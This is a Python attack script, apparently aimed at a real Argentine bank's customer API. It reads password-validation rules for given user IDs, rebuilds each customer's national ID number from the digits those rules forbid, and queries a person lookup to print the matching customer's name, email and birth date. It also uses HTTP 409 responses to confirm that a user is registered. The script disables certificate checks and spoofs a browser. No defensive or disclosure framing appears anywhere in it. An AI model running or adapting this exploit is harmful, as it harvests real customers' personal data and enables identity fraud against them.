#!/usr/bin/env python3
import json, re, time, requests
requests.packages.urllib3.disable_warnings()
S = requests.Session(); S.trust_env = False
S.headers.update({"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/126.0 Safari/537.36",
                  "Accept": "application/json"})
B = "https://personas.supervielle.com.ar"
for i in [13007900, 13000000, 13012578]:
    r = S.get(f"{B}/obi/usuarios/api/reglas-validacion/{i}", verify=False, timeout=25)
    if r.status_code != 200:
        print(i, r.status_code); continue
    # 第4条 clave 规则: (?!.*(YYYY|DDMM|MMDD|PPPP|SSSS))
    m = re.findall(r"\(\?!\.\*\((\d{4})\|(\d{4})\|(\d{4})\|(\d{4})\|(\d{4})\)\)", r.text)[-1]
    y, ddmm, mmdd, pre, suf = m
    for dni in [pre + suf, pre + suf[1:]]:   # 8位 / 7位(重叠1位)
        q = S.get(f"{B}/obi/usuarios/api/personas/filtro",
                  params={"numero_documento": dni}, verify=False, timeout=25)
        if q.status_code == 200:
            p = q.json()
            if p.get("id") == i:
                print(i, m, "->", dni, p.get("nombre"), p.get("apellido"),
                      p.get("email"), p.get("fecha_nacimiento")); break
        elif q.status_code == 409:            # 已注册用户的 DNI 存在性坐实
            print(i, m, "->", dni, "409 registered"); break
        time.sleep(1.5)
    time.sleep(1.5)